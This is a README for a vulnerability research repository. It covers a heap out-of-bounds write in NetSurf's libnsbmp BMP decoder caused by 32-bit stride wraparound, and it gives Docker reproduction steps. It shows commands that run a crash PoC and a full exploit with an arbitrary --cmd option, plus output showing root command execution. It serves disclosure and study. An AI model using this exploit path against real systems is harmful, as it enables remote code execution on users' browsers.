# NetSurf libnsbmp heap out-of-bounds write

Check out [this upstream bug report](https://bugs.netsurf-browser.org/mantis/view.php?id=2931) to follow how the issue was reported and fixed upstream.

Detailed analysis: [中文报告](docs/REPORT_ZH.md) | [English report](docs/REPORT_EN.md)

## Vulnerability Overview

libnsbmp is the BMP decoder used by NetSurf. It computes the row stride in 32-bit unsigned arithmetic, so a BMP whose width is close to `INT32_MAX` makes the multiplication wrap and the decode loop writes pixels past the allocated buffer. The out-of-bounds writes overwrite graphics surface objects on the heap, which in the Debian i386 packages gives arbitrary command execution inside the browser process.

## Repository Layout

```text
.
├── README.md
├── docs/
│   ├── REPORT_ZH.md
│   └── REPORT_EN.md
└── poc/
    ├── docker-compose.yml
    ├── Dockerfile
    └── exp/
        ├── crash.py
        └── exp.py
```

| Path | Description |
| --- | --- |
| `docs/REPORT_ZH.md` | Chinese analysis report |
| `docs/REPORT_EN.md` | English analysis report |
| `poc/Dockerfile` | Debian i386 image with `netsurf-fb` and `python3` |
| `poc/docker-compose.yml` | Single-container compose file |
| `poc/exp/crash.py` | Minimal crash PoC: a 74-byte BMP that makes the decoder drop the process with SIGSEGV |
| `poc/exp/exp.py` | Payload generator, local HTTP server and PIE base sweep |

## Reproduction

```sh
cd poc
docker compose up -d --build
docker compose exec target python3 /opt/poc/exp/exp.py
```

```text
SUCCESS attempt=334 base=0x565a3000
uid=0(root) gid=0(root) groups=0(root)
```

![](./run.png)

Out-of-bounds write only:

```sh
docker compose exec target python3 /opt/poc/exp/crash.py
```

```text
netsurf-fb exit=-11
```

Run a different command (it must write `/tmp/win.txt`, which the script uses as the hit marker):

```sh
docker compose exec target python3 /opt/poc/exp/exp.py --cmd 'id > /tmp/win.txt'
```

Clean up:

```sh
docker compose down -v
```
